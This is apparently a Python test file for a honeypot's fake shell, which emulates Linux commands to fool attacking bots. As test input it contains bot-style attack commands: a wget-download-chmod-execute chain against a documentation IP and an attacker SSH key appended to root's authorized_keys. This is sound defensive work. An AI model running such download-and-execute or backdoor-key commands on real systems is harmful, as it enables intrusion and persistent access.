from beeflag.sensors.fake_shell import FakeShell, unescape


def run(shell: FakeShell, line: str) -> str:
    return shell.run(line)[0]


def test_uname_and_identity():
    shell = FakeShell("box", "root")
    assert run(shell, "uname -a").startswith("Linux box 5.15.0-91-generic #101-Ubuntu")
    assert run(shell, "uname -s -m") == "Linux x86_64\n"
    assert run(shell, "whoami") == "root\n"
    assert run(shell, "id").startswith("uid=0(root)")
    assert shell.prompt == "root@box:~# "


def test_cd_and_pwd():
    shell = FakeShell()
    assert run(shell, "cd /tmp && pwd") == "/tmp\n"
    assert shell.prompt.endswith(":/tmp# ")
    out, status = shell.run("cd /nope")
    assert "No such file or directory" in out and status == 1


def test_chain_operators():
    shell = FakeShell()
    assert run(shell, "false && echo no || echo yes") == "yes\n"
    assert run(shell, "echo a; echo b") == "a\nb\n"
    assert run(shell, "echo 'a;b' ; echo c") == "a;b\nc\n"


def test_echo_escapes_used_by_bots():
    shell = FakeShell()
    assert run(shell, r'echo -e "\x61\x75\x74\x68\x5F\x6F\x6B\x0A"') == "auth_ok\n\n"
    assert unescape(r"\x41\n") == "A\n"


def test_cpu_core_count_pipeline():
    shell = FakeShell(troll=True)
    assert run(shell, "cat /proc/cpuinfo | grep name | wc -l") == "128\n"
    model = run(shell, "cat /proc/cpuinfo | grep name | head -n 1 | awk '{print $4,$5,$6}'")
    assert model == "AMD EPYC 7543\n"


def test_unknown_command():
    out, status = FakeShell().run("frobnicate --now")
    assert out == "frobnicate: command not found\n" and status == 127


def test_busybox_detection_probe():
    out, status = FakeShell(troll=True).run("/bin/busybox BEEFLAG")
    assert out == "BEEFLAG: applet not found\n" and status == 127


def test_wget_resolves_names_but_not_addresses():
    shell = FakeShell("srv", "root")
    out = run(shell, "wget http://203.0.113.9:8080/x.sh 2>&1")
    assert "Resolving" not in out
    assert "\nConnecting to 203.0.113.9:8080... connected.\n" in out
    out = run(shell, "wget https://files.example/x.sh 2>&1")
    assert "\nResolving files.example (files.example)... " in out
    assert "|:443... connected.\n" in out


def test_wget_leaves_a_file_and_never_fetches():
    shell = FakeShell()
    out = run(shell, "cd /tmp; wget http://203.0.113.9/x.sh; chmod +x x.sh; ./x.sh")
    assert "saved" in out
    assert shell.fs.is_file("/tmp/x.sh")
    assert shell.fs.read("/tmp/x.sh") == ""


def test_redirect_into_authorized_keys():
    shell = FakeShell()
    run(shell, 'echo "ssh-rsa AAAA attacker" >> ~/.ssh/authorized_keys')
    assert run(shell, "cat /root/.ssh/authorized_keys").endswith("ssh-rsa AAAA attacker\n")
    assert run(shell, "ls /nope 2>/dev/null") == ""


def test_command_substitution_and_variables():
    shell = FakeShell()
    assert run(shell, "echo $(whoami) $HOME") == "root /root\n"
    assert run(shell, "sh -c 'echo hi'") == "hi\n"


def test_exit():
    shell = FakeShell()
    shell.run("exit")
    assert shell.exited


def test_head_and_tail_bytes_and_offsets():
    shell = FakeShell()
    run(shell, "printf 'abcdef\nline2\nline3\n' > /tmp/f")
    assert run(shell, "head -c 3 /tmp/f") == "abc"
    assert run(shell, "head -c3 /tmp/f") == "abc"
    assert run(shell, "tail -c 6 /tmp/f") == "line3\n"
    assert run(shell, "tail -n +2 /tmp/f") == "line2\nline3\n"
    assert run(shell, "tail -n 1 /tmp/f") == "line3\n"
    assert run(shell, "cat /tmp/f | head -n 1") == "abcdef\n"


def test_gpu_hunter_commands_look_real():
    shell = FakeShell()
    assert run(shell, "lspci | grep VGA -c") == "1\n"
    vga = run(shell, "lspci | grep VGA | cut -f5- -d ' '")
    assert len(vga.split()) > 1  # the whole vendor and model, not one word
    assert run(shell, "echo a:b:c:d | cut -d: -f2-3") == "b:c\n"
    assert run(shell, "echo abcdef | cut -c2-4") == "bcd\n"
    assert run(shell, "printf 'x\ny\n' | grep . -c") == "2\n"
    up = run(shell, "uptime -p")
    assert up.startswith("up ") and "week" in up
    assert " 1 hours" not in up and " 1 minutes" not in up
